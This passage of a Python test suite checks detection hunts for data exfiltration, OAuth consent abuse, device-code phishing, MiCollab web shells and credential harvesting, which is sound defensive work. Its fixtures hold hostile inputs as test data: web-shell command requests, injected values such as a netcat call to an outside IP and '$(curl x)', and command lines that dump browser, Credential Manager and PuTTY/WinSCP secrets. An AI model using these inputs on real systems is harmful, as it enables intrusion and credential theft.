    [dict(url="https://gfs262n300.userstorage.mega.co.nz/dl/abc", bytes_out=450, bytes_in=300000, user="bob", src="10.0.0.7", t=i % 3600) for i in range(120000)],
    [dict(dest=d, bytes_out=200 * MB, bytes_in=MB, user="svc", src="10.0.0.6") for d in ("2001:db8:10::1", "2001:db8:10::2", "2001:db8:10::3")],
    # '-' in user or src must not hide cs_username or c_ip and merge two people or hosts into one row
    [dict(url_domain="mega.nz", bytes_out=30 * MB, user="-", cs_username=u, src="10.0.0.5") for u in ("amy", "bob")],
    [dict(url_domain="mega.nz", bytes_out=30 * MB, user="svc", src="-", c_ip=ip) for ip in ("10.0.0.5", "10.0.0.6")],
]


def test_large_upload_spl_attacks():
    for events, dom, want in UPLOAD_ATTACKS:
        got = upload_spl(events)
        assert got.get(dom) == want, (dom, got, want)


def test_large_upload_spl_benign():
    for events in UPLOAD_BENIGN:
        assert upload_spl(events) == {}, (events[0], upload_spl(events))


def test_large_upload_spl_filters_before_stats():
    spl = _read(UPLOAD_SPL)
    assert spl, "large-upload SPL hunt missing"
    assert spl.index("NOT match(domain") < spl.index("| fillnull") < spl.index("| stats")
    assert "first_seen" in spl and "last_seen" in spl and "eventstats" not in spl


# ---------- T1528 OAuth consent (KQL): which app a row is about ----------
OAUTH_KQL = "kql/initial-access/suspicious-oauth-app-consent.kql"


def oauth_app(target, allowed_ids=()):
    """Emulate the app identity and object ID allowlist: (AppDisplayName, ServicePrincipalId), or None if allowlisted."""
    kql = _read(OAUTH_KQL)
    _pin(kql, "| mv-apply P = TargetResources[0].modifiedProperties on (\n",
         r'summarize Props = make_bag(bag_pack(tostring(P.displayName), trim(@"[\x22\s]+", tostring(P.newValue)))))',
         'ClientId = tostring(Props["ServicePrincipal.ObjectID"])',
         'AppDisplayName = iff(isnotempty(ClientId), tostring(Props["ServicePrincipal.DisplayName"]), tostring(TargetResources[0].displayName))',
         "ServicePrincipalId = coalesce(ClientId, tostring(TargetResources[0].id))",
         "| where array_length(AllowedServicePrincipalIds) == 0 or not(ServicePrincipalId in~ (AllowedServicePrincipalIds))",
         "by ActorUPN, ActorIP, AppDisplayName, ServicePrincipalId, Result")
    assert kql.index("ServicePrincipalId = coalesce(") < kql.index("| where array_length(AllowedServicePrincipalIds)")
    props = {p["displayName"]: re.sub(r'^["\s]+|["\s]+$', "", p["newValue"]) for p in target["modifiedProperties"]}
    client = props.get("ServicePrincipal.ObjectID", "")
    app = (props.get("ServicePrincipal.DisplayName", "") if client else target["displayName"], client or target["id"])
    return None if app[1].lower() in allowed_ids else app


def test_oauth_direct_grant_names_the_client_app():
    def grant(prop, value, **client):  # direct grants: the resource API is the target, the client app is in the properties
        rows = [(prop, value), *((f"ServicePrincipal.{k}", v) for k, v in client.items())]
        return dict(displayName="Microsoft Graph", id="graph-id", modifiedProperties=[dict(displayName=k, newValue=f'"{v}"') for k, v in rows])
    evil = grant("AppRole.Value", "Mail.Read", ObjectID="evil-id", DisplayName="Free PDF")
    good = grant("DelegatedPermissionGrant.Scope", "Mail.Read", ObjectID="crm-id", DisplayName="CRM")
    assert oauth_app(evil) == ("Free PDF", "evil-id") and oauth_app(good) == ("CRM", "crm-id")  # separate rows
    assert oauth_app(good, ["crm-id"]) is None and oauth_app(evil, ["crm-id"])
    assert oauth_app(grant("DelegatedPermissionGrant.Scope", "Mail.Read", ObjectID="x-id")) == ("", "x-id")  # never "Microsoft Graph" for a client
    assert oauth_app(grant("AppRole.Value", "Mail.Read")) == ("Microsoft Graph", "graph-id")  # client not logged: the target is all there is
    consent = dict(displayName="CRM", id="crm-id", modifiedProperties=[dict(displayName="ConsentAction.Permissions", newValue='"Mail.Read"')])
    assert oauth_app(consent) == ("CRM", "crm-id")


# ---------- T1098.005 / T1528 device-code phishing + rogue Entra device registration (KQL) ----------
DCP_KQL = "kql/persistence/device-code-phish-rogue-device-registration.kql"


def dcp_kql(events, kql=None):
    """Emulate the hunt: device-code sign-ins per user joined to scripted-UA sign-ins and device registrations
    inside CorrelationWindow; labels and severity come from the Signal/Severity case() blocks. AuditLogs rows
    (op, cid, user = InitiatedBy UPN, targets = TargetResources, name/os = device properties) are stitched by CorrelationId."""
    import json
    kql = kql or _read(DCP_KQL)
    assert kql, "device-code phishing KQL hunt missing"
    rx = dict(re.findall(r'let (\w+Rx) = @"(.*)";', kql))
    builds, allowed, ops = (_kql_list(kql, n) for n in ("RogueOsBuilds", "AllowedUsers", "DeviceOps"))
    window = int(re.search(r"let CorrelationWindow = (\d+)h;", kql).group(1))
    dev_ops = re.findall(r'set_has_element\(Ops, "([^"]+)"\)', kql)  # a stitched group needs one of these
    _pin(kql, 'AuthenticationProtocol == "deviceCode"', "where UserAgent matches regex ScriptedUaRx",
         "where FTime between (DcTime .. (DcTime + CorrelationWindow))",
         "extract(TargetUpnRx, 1, tostring(TargetResources))", "by CorrelationId",
         'isnotempty(Name) and OperationName in~ ("%s"))' % '", "'.join(dev_ops),
         'Kind = iff(DeviceName matches regex RogueNameRx or OsVersion in (RogueOsBuilds), "RogueDevice", "DeviceReg")')
    dc, follow, audit = [], [], defaultdict(list)
    for i, e in enumerate(events):
        user = (e.get("user") or "").lower()
        if e.get("op", "").lower() in ops:
            audit[e.get("cid", i)].append(e)
        elif not user:
            continue
        elif e.get("protocol") == "deviceCode":
            if user not in allowed:
                dc.append((user, e["t"]))
        if e.get("op") or not user or (e.get("protocol") == "deviceCode" and '| where AuthenticationProtocol != "deviceCode"' in kql):
            continue
        if e.get("ua") and re.search(rx["ScriptedUaRx"], e["ua"]):
            follow.append((user, e["t"], "ScriptedUA"))
    for rows in audit.values():
        if not {r["op"] for r in rows} & set(dev_ops):
            continue
        upns = [m[1] if m else r.get("user") for r in rows
                for m in [None if r.get("user") else re.search(rx["TargetUpnRx"], json.dumps(r.get("targets", [])))]]
        user = next((u.lower() for u in upns if u), None)
        if not user:
            continue
        name = next((r["name"] for r in rows if r.get("name") and r["op"].lower() in (o.lower() for o in dev_ops)), "")
        os_ = next((r["os"] for r in rows if r.get("os")), "")
        rogue = bool(re.search(rx["RogueNameRx"], name)) or os_ in builds
        follow.append((user, min(r["t"] for r in rows), "RogueDevice" if rogue else "DeviceReg"))
    kinds = {}
    for user, t0 in dc:
        for u, t, kind in follow:
            if u == user and t0 <= t <= t0 + window:
                kinds.setdefault(user, set()).add(kind)
    sig = re.search(r"Signal = case\((.*?)\)\n", kql, re.S).group(1)
    pairs, default = re.findall(r'set_has_element\(Kinds, "(\w+)"\), "([^"]+)"', sig), re.findall(r'"([^"]+)"\s*$', sig)[0]
    assert 'Severity = iff(set_has_element(Kinds, "RogueDevice"), "critical", "high")' in kql
    out = {}
    for user, ks in kinds.items():
        label = next((lbl for k, lbl in pairs if k in ks), default)
        out[user] = (label, "critical" if "RogueDevice" in ks else "high")
    return out


def _dc(user, t=0):
    return dict(user=user, t=t, protocol="deviceCode", ua="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36")


def _ni(user, ua, t=1):
    return dict(user=user, t=t, ua=ua)


def _reg(user, name, os_, t=2, op="Add device"):
    return dict(user=user, t=t, op=op, name=name, os=os_)


def test_device_code_phish_kql_stitch():
    # "Add device" has no user; the owner/user event carries the UPN in TargetResources (slot not documented)
    device = dict(op="Add device", cid="c1", t=2, user=None, name="MH-51FB898341CEA47A", os="10.0.19041.928",
                  targets=[dict(type="Device", displayName="MH-51FB898341CEA47A")])
    for op in ("Add registered owner to device", "Add registered users to device"):
        for targets in ([dict(type="Device", displayName="MH-51FB898341CEA47A", userPrincipalName=""), dict(type="User", userPrincipalName="V@x.com")],
                        [dict(type="User", userPrincipalName="V@x.com"), dict(type="Device", displayName="MH-51FB898341CEA47A")]):
            owner = dict(op=op, cid="c1", t=3, user=None, targets=targets)
            got = dcp_kql([_dc("v@x.com"), device, owner])
            assert got == {"v@x.com": ("Rogue Device Registration after Device Code", "critical")}, (op, targets, got)
    # different CorrelationId: nothing ties the device to the user; an owner event alone is not a registration
    assert dcp_kql([_dc("v@x.com"), device, dict(op="Add registered owner to device", cid="c2", t=3, targets=[dict(userPrincipalName="v@x.com")])]) == {}
    assert dcp_kql([_dc("v@x.com"), dict(op="Add registered owner to device", cid="c1", t=3, targets=[dict(userPrincipalName="v@x.com")])]) == {}


def test_device_code_phish_kql_attacks():
    rogue = "Rogue Device Registration after Device Code"
    cases = [  # (events, expected label, severity) for user v@x.com
        ([_dc("v@x.com"), _ni("v@x.com", "python-requests/2.32.5"), _reg("v@x.com", "MH-51FB898341CEA47A", "10.0.19041.928")], rogue, "critical"),
        ([_dc("v@x.com"), _reg("v@x.com", "DESKTOP-A1B2C3D4", "10.0.19041.928", op="Register device")], rogue, "critical"),
        ([_dc("v@x.com"), _reg("v@x.com", "DESKTOP-Q7Z2KD", "10.0.19045.2006")], rogue, "critical"),
        ([_dc("v@x.com"), _reg("v@x.com", "Device-9f3a1c7e", "10.0.26100")], rogue, "critical"),
        ([_dc("v@x.com"), _reg("v@x.com", "GraphSpy-Device", "10.0.26100")], rogue, "critical"),
        ([_dc("v@x.com"), _reg("v@x.com", "LAPTOP-RENAMED", "10.0.19045.0")], rogue, "critical"),  # build alone
        ([_dc("v@x.com"), _ni("v@x.com", "python-httpx/0.27.0")], "Scripted Sign-in after Device Code", "high"),
        ([dict(_dc("v@x.com"), ua="python-requests/2.32.5"), _ni("v@x.com", "python-requests/2.32.5")], "Scripted Sign-in after Device Code", "high"),
        ([_dc("v@x.com"), _ni("v@x.com", "node")], "Scripted Sign-in after Device Code", "high"),
        ([_dc("v@x.com"), _ni("v@x.com", "node-fetch/1.0 (+https://github.com/bitinn/node-fetch)")], "Scripted Sign-in after Device Code", "high"),
        ([_dc("v@x.com"), _ni("v@x.com", "undici")], "Scripted Sign-in after Device Code", "high"),
        ([_dc("v@x.com"), _ni("v@x.com", "axios/1.7.2")], "Scripted Sign-in after Device Code", "high"),
        ([_dc("v@x.com"), _ni("v@x.com", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/120.0.0.0 Safari/537.36")], "Scripted Sign-in after Device Code", "high"),
        ([_dc("v@x.com"), _ni("v@x.com", "python-requests/2.34.2", t=23)], "Scripted Sign-in after Device Code", "high"),
    ] + [([_dc("v@x.com"), _ni("v@x.com", ua)], "Scripted Sign-in after Device Code", "high") for ua in (
        "Python/3.12 aiohttp/3.9.5", "Go-http-client/1.1", "Go-http-client/2.0", "curl/8.5.0", "Python-urllib/3.11",
        "python-urllib3/2.2.1", "okhttp/4.12.0", "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.22621.2506",
        # PHP/Java/Perl kit backends, Postman, wget, libcurl bindings, Bun and Deno
        "GuzzleHttp/7", "Apache-HttpClient/4.5.14 (Java/17.0.10)", "Java/17.0.10", "PostmanRuntime/7.39.0", "Wget/1.21.4",
        "PycURL/7.45.3 libcurl/8.6.0", "Bun/1.1.20", "Deno/1.45.2", "libwww-perl/6.77",
        "Java-http-client/17.0.2", "Java-http-client/21.0.1")]  # JDK 11+ java.net.http default
    for events, label, sev in cases:
        assert dcp_kql(events).get("v@x.com") == (label, sev), (events, dcp_kql(events))


def test_device_code_phish_kql_benign():
    win11 = "10.0.26100.2605"
    cases = [
        [_reg("hr@x.com", "CORP-LT-0042", win11)],  # Autopilot/Intune join, no device-code sign-in
        [_reg("hr@x.com", "DESKTOP-ABC1234", "10.0.19041.928")],  # no device code at all
        [_dc("room@x.com"), _ni("room@x.com", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Teams/1.6")],  # Teams Rooms
        [_dc("v@x.com")],  # device-code sign-in alone
        [dict(_dc("v@x.com"), ua="python-requests/2.32.5")],  # a device-code sign-in is not its own follow-up
        [dict(_dc("v@x.com", t=t), ua="python-requests/2.32.5") for t in (0, 1)],  # nor is its retry after AADSTS50199
        [_dc("v@x.com"), _ni("v@x.com", "python-requests/2.32.5", t=25)],  # outside window
        [_ni("v@x.com", "python-requests/2.32.5", t=0), _dc("v@x.com", t=1)],  # scripted use before the device code
        [_dc("v@x.com"), _ni("w@x.com", "python-requests/2.32.5")],  # different user
        [_dc("v@x.com"), _ni("v@x.com", "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.17928; Pro)")],
        [_dc("v@x.com"), _ni("v@x.com", "nodemon-helper/1.0")],
    ]
    for events in cases:
        assert dcp_kql(events) == {}, (events, dcp_kql(events))
    # real Windows default names (DESKTOP- + 7) on a current build are not rogue, only "Device Registration" (high)
    got = dcp_kql([_dc("v@x.com"), _reg("v@x.com", "DESKTOP-ABC1234", win11)])
    assert got == {"v@x.com": ("Device Registration after Device Code", "high")}, got
    assert dcp_kql([_dc("v@x.com"), _reg("v@x.com", "MH-51FB898341CEA47AX", win11)])["v@x.com"][1] == "high"
    # each tool-default name is rogue on its own, even with a current build
    for name in ("MH-51FB898341CEA47A", "DESKTOP-A1B2C3D4", "Device-9f3a1c7e", "GraphSpy-Device"):
        assert dcp_kql([_dc("v@x.com"), _reg("v@x.com", name, win11)])["v@x.com"][1] == "critical", name
    # DESKTOP- + 6 is a valid hostname (Autopilot template, asset tag): only the tool build makes it critical
    for name in ("DESKTOP-482913", "DESKTOP-JSMITH", "DESKTOP-HR0042"):
        assert dcp_kql([_dc("v@x.com"), _reg("v@x.com", name, win11)])["v@x.com"][1] == "high", name
    kql = _read(DCP_KQL)
    # empty UPNs (unresolved failed sign-ins, ownerless Autopilot registrations) must not join each other on ""
    assert len(re.findall(r"\| where isnotempty\(User\)", kql)) >= 2
    # the device name comes from a row that actually has one, not an empty "Register device" row
    assert re.search(r"DeviceName = take_anyif\(\w+, isnotempty\(\w+\) and OperationName", kql)
    # tuned allowlist: admin running `az login --use-device-code` then scripted refreshes
    kql = _read(DCP_KQL).replace("let AllowedUsers = dynamic([]);", 'let AllowedUsers = dynamic(["cloudadmin@x.com"]);')
    assert dcp_kql([_dc("CloudAdmin@x.com"), _ni("cloudadmin@x.com", "python-requests/2.31.0")], kql) == {}


# ---------- Mitel MiCollab web shells (web/proxy/WAF logs, SPL) ----------
MITEL_SPL = "spl/initial-access/mitel-micollab-webshell.spl"


def mitel_spl(events, spl=None):
    """Emulate the MiCollab SPL hunt: sig_* evals (with method/client gates), row filter, per-client window, case() labels.
    events: dicts with full (decoded path?query), method, client, ua, target, t (seconds). Returns {(client, full): (label, ioc)}."""
    import urllib.parse
    spl = spl or _read(MITEL_SPL)
    assert spl, "MiCollab SPL hunt missing"
    sigs = re.findall(r'eval (sig_\w+)=if\(([^\n]*?)match\((\w+), "((?:[^"\\]|\\.)*)"\), 1, 0\)', spl)
    assert len(sigs) >= 5, sigs
    span = {"m": 60, "h": 3600}
    n, u = re.search(r"bin _time AS win span=(\d+)([mh])", spl).groups()
    win = int(n) * span[u]
    ioc_ips = re.findall(r'"([^"]+)"', re.search(r"eval ioc=if\(in\(client, ([^)]*)\)", spl).group(1))
    ioc_ua = py(re.search(r'eval ioc=if\([^\n]*match\(ua, "((?:[^"\\]|\\.)*)"\)', spl).group(1))
    labels = re.findall(r'^\s+((?:\w+=1(?: AND )?)+), "([^"]+)"', spl, re.M)
    where = re.search(r"^\| where (.*sig_.*)$", spl, re.M).group(1)
    gated = re.search(r"\(\(([^)]*)\) AND (.*)\) OR sig_egress", where)  # web signals only count on MiCollab targets
    gated_sigs = re.findall(r"(sig_\w+)=1", gated.group(1)) if gated else []
    gate_ins = [(f, re.findall(r'"([^"]+)"', v)) for f, v in re.findall(r"in\((\w+), ([^)]*)\)", gated.group(2))] if gated else []
    _pin(spl, "| eventstats min(eval(if(sig_cgi_post=1, _time, null()))) AS first_post, max(eval(if(sig_shell_file=1, _time, null()))) AS last_shell BY client, win")
    order_eval = re.search(r"^\| eval post_then_shell=.*$", spl, re.M).group(0)
    target_expr = re.search(r"target=(.*?), egress_to=", spl).group(1)
    full_expr = re.search(r"^\| eval full=(.*)$", spl, re.M).group(1)
    rows = []
    for e in events:
        r = dict(e, key=urllib.parse.unquote(e["full"]), full=spl_str(full_expr, {"uri": e["full"]}), client=_spl_client(spl, e["client"]))
        r["target"] = spl_str(target_expr, dict(e, url_domain=e.get("target")))  # _mreq target stands in for url_domain
        r["egress_to"] = (r.get("target") or "") + " " + (r.get("url") or "")
        for name, gate, field, rx in sigs:
            ok = bool(re.search(py(rx), r.get(field, "")))
            if 'method="POST"' in gate:
                ok = ok and r.get("method") == "POST"
            if "in(client," in gate:
                ok = ok and r["client"] in re.findall(r'"([^"]+)"', gate)
            r[name] = int(ok)
        if any(r[s[0]] and (s[0] not in gated_sigs or any(r.get(f) in v for f, v in gate_ins)) for s in sigs):  # filter rows before eventstats
            rows.append(r)
    for r in rows:  # eventstats skips rows with a null BY field
        peers = [p for p in rows if r["client"] is not None and p["client"] == r["client"] and p["t"] // win == r["t"] // win]
        r["first_post"] = min((p["t"] for p in peers if p["sig_cgi_post"]), default=None)
        r["last_shell"] = max((p["t"] for p in peers if p["sig_shell_file"]), default=None)
        _spl_eval_flags(order_eval, r)
    for r in rows:
        if r.get("client") is None:
            r["client"] = "-"
    out = {}
    for r in rows:
        for cond, label in labels:
            if all(r.get(k) for k in re.findall(r"(\w+)=1", cond)):
                ioc = "ioc" if (r["client"] in ioc_ips or re.search(ioc_ua, r.get("ua", ""))) else ""
                out[(r["client"], r["key"])] = (label, ioc)
                break
    return out


def _mreq(full, method="GET", client="198.51.100.9", t=0, ua="Mozilla/5.0", target="micollab.example.com"):
    return dict(full=full, method=method, client=client, t=t, ua=ua, target=target)


def _mlabel(events, full, client="198.51.100.9"):
    return mitel_spl(events).get((client, full), (None, ""))[0]


def test_mitel_spl_webshell_requests():
    for full in ("/pictures/a1b2/shell.asp?c=id", "/pictures/x/shell.jsp?c=uname%20-a", "/awcuser/pictures/u/shell.asp?cmd=whoami",
                 "/pictures;x/a/shell.jsp?c=id", "/slides;a/s.jsp?cmd=id"):  # Tomcat drops ;params on the directory
        label = _mlabel([_mreq(full)], full.replace("%20", " "))
        assert label and "command parameter" in label.lower(), (full, label)
    # attacker-controlled Host header: case, :port, trailing dot, or a spoofed name on the MiCollab IP
    full = "/pictures/x/shell.asp?c=id"
    for ev in (_mreq(full, target="MICOLLAB.EXAMPLE.COM"), _mreq(full, target="micollab.example.com:443"),
               _mreq(full, target="micollab.example.com."), dict(_mreq(full, target=None), http_host="x", dest="192.0.2.10")):
        label = _mlabel([ev], full)
        assert label and "command parameter" in label.lower(), (ev, label)
    for full in ("/slides/conf1/x.php", "/slides/a.sh", "/slides/1/out.log", "/slides/1/r.out", "/pictures/2/s.ASPX",
                 "/pictures/p/s.jsp;jsessionid=1", "/awc/slides/q.cgi", "/pictures/a/b.py", "/pictures/a/b.pl", "/slides/x.php5",
                 "/awcuser/slides/x.phar", "/slides/x.pht", "/slides/a.php/x", "/pictures/u/shell.asp/"):
        label = _mlabel([_mreq(full)], full)
        assert label and "script file" in label.lower(), (full, label)
    for full in ("/awcuser/cgi-bin/vcs_conf_schedule?file=a.pdf;id", "/awcuser/cgi-bin/vcs_conf_schedule?name=x%7Cnc%201.2.3.4%2080",
                 "/awcuser/cgi-bin/vcs_conf_schedule?f=$(curl x)", "/awcuser/cgi-bin/vcs_conf_schedule?f=`id`",
                 "/awcuser/cgi-bin/vcs_conf_schedule?f=a%20%26%26%20id", "/awcuser/cgi-bin/vcs_conf_schedule?f=a>b",
                 "/awcuser/cgi-bin/vcs_conf_schedule?f=../../slides/x.php", "/awcuser/vcs_conf_schedule?file=a.txt%0aid",
                 "/awcuser/vcs_conf_schedule?file=a%0a;id"):
        import urllib.parse
        label = _mlabel([_mreq(full, "POST")], urllib.parse.unquote(full))
        assert label and "vcs_conf_schedule" in label, (full, label)


def test_mitel_spl_encoded_question_mark_stays_in_the_path():
    for full, want in (("/x%3F/../pictures/a/shell.asp?c=whoami", "command parameter"), ("/x%3f/../slides/a.php", "script file"),
                       ("/pictures/a/shell.asp%3Fc=id", "command parameter"), ("/pictures/a/shell.jsp%3F.png", "script file")):
        got = [v[0] for v in mitel_spl([_mreq(full)]).values()]
        assert got and want in got[0].lower(), (full, got)
    for full in ("/x?u=%3F/../pictures/a/shell.asp", "/x?u=%3F/../pictures/a.png&c=1", "/x%3F/../pictures/a/photo.png?v=1"):
        assert not mitel_spl([_mreq(full)]), full


def test_mitel_spl_cgi_post_then_shell():
    ev = [_mreq("/awcuser/cgi-bin/upload", "POST", t=100), _mreq("/pictures/abc/shell.asp?c=id", t=900, ua="curl/8.14.1")]
    got = mitel_spl(ev)
    label, ioc = got[("198.51.100.9", "/pictures/abc/shell.asp?c=id")]
    assert label.startswith("1 ") and "cgi" in label.lower(), label
    assert ioc, "curl/8.14.1 should add the IOC label"
    assert got[("198.51.100.9", "/awcuser/cgi-bin/upload")][0] == label  # the POST joins the same output row as context
    assert not mitel_spl([_mreq("/awcuser/cgi-bin/upload", "POST")])  # a CGI POST alone is not a finding
    # different client or next window: no correlation, still the lower-priority label
    for ev in ([_mreq("/awcuser/cgi-bin/x", "POST", client="203.0.113.1"), _mreq("/slides/x.php")],
               [_mreq("/awcuser/cgi-bin/x", "POST", t=0), _mreq("/slides/x.php", t=3 * 3600)]):
        assert not mitel_spl(ev)[("198.51.100.9", "/slides/x.php")][0].startswith("1 "), ev
    # script request first, CGI POST later: not "POST then script", and the POST alone is no finding
    before = [_mreq("/slides/x.php", t=300), _mreq("/awcuser/cgi-bin/x", "POST", t=1200)]
    got = mitel_spl(before)
    assert got[("198.51.100.9", "/slides/x.php")][0].startswith("3 ") and len(got) == 1, got
    assert mitel_spl(before + [_mreq("/slides/y.php", t=1300)])[("198.51.100.9", "/slides/y.php")][0].startswith("1 ")
    assert mitel_spl([_mreq("/slides/x.php", client="204.76.203.204")])[("204.76.203.204", "/slides/x.php")][1]


def test_mitel_spl_benign():
    for full, method in (("/pictures/u123/avatar.png", "GET"), ("/pictures/u1/photo.JPG?v=3", "GET"), ("/slides/conf9/deck.pdf", "GET"),
                         ("/slides/conf9/q4.pptx", "GET"), ("/slides/conf9/s1.gif", "GET"), ("/awcuser/cgi-bin/vcs_conf_schedule?file=deck.pptx", "POST"),
                         ("/awcuser/cgi-bin/vcs_conf_schedule;jsessionid=ab12?x=1", "GET"), ("/awcuser/cgi-bin/login", "POST"),
                         ("/awcuser/index.php", "GET"), ("/awcuser/cgi-bin/vcs_conf_schedule?a=1&b=2", "GET"),
                         ("/pictures/logs/slides.png", "GET"), ("/docs/shell.php?c=1", "GET"), ("/pictures/a.log.png", "GET"),
                         ("/awcuser/cgi-bin/vcs_conf_schedule?action=list&&tz=UTC", "GET")):
        assert not mitel_spl([_mreq("/awcuser/cgi-bin/login", "POST"), _mreq(full, method)]), (full, mitel_spl([_mreq(full, method)]))
    # ordinary browsing in proxy logs: /pictures/ and /slides/ folders on sites that are not MiCollab
    for target, full in (("github.com", "/acme/kubecon-talk/blob/main/slides/build.sh"), ("raw.githubusercontent.com", "/acme/talk/main/slides/render.py"),
                         ("github.com", "/jdoe/dotfiles/blob/master/Pictures/wallpaper.sh"), ("club.example.org", "/pictures/index.php?c=12&page=2"),
                         ("talks.example.com", "/slides/deck/index.html?v=1&c=20261201"), ("intranet01", "/pictures/thumb.php")):
        assert not mitel_spl([_mreq(full, target=target)]), (target, full)


def test_mitel_spl_unknown_client_not_correlated():
    # two sources with no client field in one hour are not "the same client"
    for client in (None, "-"):
        got = mitel_spl([_mreq("/awcuser/cgi-bin/upload", "POST", client=client, t=0), _mreq("/pictures/test.php", client=client, t=60)])
        assert got[("-", "/pictures/test.php")][0].startswith("3 "), got


def spl_str(expr, r):
    """Evaluate a SPL string expression (coalesce, replace, urldecode, '.') against field dict r."""
    import urllib.parse
    fns = {"coalesce": lambda *a: next((x for x in a if x is not None), None), "urldecode": urllib.parse.unquote,
           "nullif": lambda a, b: None if a == b else a,
           "lower": lambda v: None if v is None else v.lower(), "ltrim": lambda v, c: None if v is None else v.lstrip(c),
           "replace": lambda v, rx, w: None if v is None else re.sub(py(rx), w, v)}
    out = re.sub(r'"((?:[^"\\]|\\.)*)"|([A-Za-z_]\w*)(\()?|\s\.\s',
                 lambda m: repr(m[1].replace('\\"', '"')) if m[1] is not None else
                 (f"F[{m[2]!r}](" if m[3] else f"r.get({m[2]!r})") if m[2] else " + ", expr)
    return eval(out, {"F": fns, "r": r})  # expression from this repo's own query file


def test_mitel_spl_normalization():
    spl = _read(MITEL_SPL)
    expr = re.search(r"^\| eval full=(.*)$", spl, re.M).group(1)
    cases = [  # fields -> decoded full
        (dict(uri_path="/awcuser/vcs_conf_schedule", uri_query="f=a;id"), "/awcuser/vcs_conf_schedule?f=a;id"),
        (dict(uri_path="/awcuser/vcs_conf_schedule", url="https://mc/awcuser/vcs_conf_schedule?f=a;id"), "/awcuser/vcs_conf_schedule?f=a;id"),
        (dict(uri_path="/pictures/u/a.png", url="https://mc/pictures/u/a.png?cmd=id"), "/pictures/u/a.png?cmd=id"),
        (dict(url="https://mc/pictures/u/a.png?cmd=id"), "https://mc/pictures/u/a.png?cmd=id"),
        (dict(cs_uri_stem="/slides/x.php", cs_uri_query="c=%7Cid"), "/slides/x.php?c=|id"),
        # Splunk access-request extraction and Blue Coat cs-uri-query keep the leading '?'
        (dict(uri_path="/pictures/u/a.png", uri_query="?c=id"), "/pictures/u/a.png?c=id"),
        (dict(uri_path="/pictures/x/avatar.png", cs_uri_query="?cmd=id"), "/pictures/x/avatar.png?cmd=id"),
    ]
    for fields, want in cases:
        assert spl_str(expr, fields) == want, (fields, spl_str(expr, fields))


def test_mitel_spl_egress_needs_host_list():
    ev = [_mreq("/t", client="10.1.2.3", target="freeware-x-y.trycloudflare.com"), _mreq("/?format=json", client="10.1.2.3", target="api.ipify.org")]
    assert not mitel_spl(ev)  # placeholder list does not hold the host
    spl = _read(MITEL_SPL)
    m = re.search(r"eval sig_egress=if\(in\(client, ([^)]*)\)", spl)
    tuned = spl.replace(m.group(0), m.group(0).replace(m.group(1), '"10.1.2.3"'))
    got = mitel_spl(ev, tuned)
    assert len(got) == 2 and all("tunnel" in v[0].lower() for v in got.values()), got
    assert not mitel_spl([_mreq("", client="10.1.2.3", target="www.mitel.com")], tuned)
    assert not mitel_spl([_mreq("", client="10.9.9.9", target="api.ipify.org")], tuned)  # not a MiCollab host
    # proxy CONNECT host:port, and proxy logs whose only destination is the url field
    connect = mitel_spl([_mreq("", client="10.1.2.3", target="api.ipify.org:443")], tuned)
    url_only = mitel_spl([dict(_mreq("/ip", client="10.1.2.3", target="proxy01"), url="http://ifconfig.me/ip")], tuned)
    assert connect and url_only, (connect, url_only)
    assert not mitel_spl([dict(_mreq("/", client="10.1.2.3", target="proxy01"), url="http://api.ipify.org.evil.example/x")], tuned)


def test_mitel_spl_base_search_terms():
    spl = _read(MITEL_SPL)
    base = re.search(r"^\(index=web OR index=proxy\) \(([^)]*)\)$", spl, re.M)
    assert base, "base search must narrow the indexes with indexed terms"
    terms = base.group(1).split(" OR ")
    assert terms == ["awcuser", "pictures", "slides", "vcs_conf_schedule", "trycloudflare", "sslip", "ipify", "ifconfig", "icanhazip"], terms
    # every signal regex names one of the terms, so no signal is filtered out before it is evaluated
    for name, _, _, rx in re.findall(r'eval (sig_\w+)=if\(([^\n]*?)match\((\w+), "((?:[^"\\]|\\.)*)"\), 1, 0\)', spl):
        assert any(t in rx for t in terms), name
    egress = re.search(r"sig_egress=[^\n]*\((trycloudflare[^)]*)\)", spl).group(1)
    for dom in egress.split("|"):
        assert any(t in dom for t in terms), dom


def test_mitel_spl_filters_before_eventstats():
    spl = _read(MITEL_SPL)
    assert spl, "MiCollab SPL hunt missing"
    # fillnull after eventstats: rows with no client must not be correlated as one "-" client
    assert spl.index("| where ") < spl.index("| eventstats") < spl.index("| fillnull")
    assert re.search(r"eventstats .* BY client, win", spl)


# ---------- T1555.003 / T1555.004 / T1552.001 script-host credential harvest (CQL, DEUTZ SerDia zz9911) ----------
CRED_HARVEST = "cql/credential-access/script-host-credential-harvest.cql"
CRED_PS = SYS32 + r"WindowsPowerShell\v1.0\powershell.exe"
CRED_CASES = [  # (image, cmd, parent, grandparent, expected Signal or None)
    (SYS32 + "findstr.exe", r'findstr /s /i /m "Login Data" C:\Users\*', "cmd.exe", "wscript.exe", "Browser Credential Store Search"),
    (SYS32 + "findstr.exe", r"findstr /s /m /c:Cookies C:\Users\bob\AppData\Local\*", "wscript.exe", "explorer.exe", "Browser Credential Store Search"),
    (SYS32 + r"WindowsPowerShell\v1.0\powershell.exe", r"powershell -c gci $env:APPDATA -r | Select-String -Pattern 'logins.json','key4.db'", "cscript.exe", "", "Browser Credential Store Search"),
    (SYS32 + "cmdkey.exe", "cmdkey /list", "powershell.exe", "wscript.exe", "Windows Credential Manager Enumeration"),
    (SYS32 + "cmdkey.exe", "cmdkey.exe /list:Domain:target=TERMSRV/srv01", "cmd.exe", "mshta.exe", "Windows Credential Manager Enumeration"),
    (SYS32 + "vaultcmd.exe", r'vaultcmd /listcreds:"Windows Credentials" /all', "cmd.exe", "svchost.exe", "Windows Credential Manager Enumeration"),
    (SYS32 + "reg.exe", r"reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s", "wscript.exe", "explorer.exe", "PuTTY or WinSCP Saved Sessions Read"),
    (SYS32 + "reg.exe", r'reg export "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" C:\ProgramData\x\w.reg /y', "cmd.exe", "cscript.exe", "PuTTY or WinSCP Saved Sessions Read"),
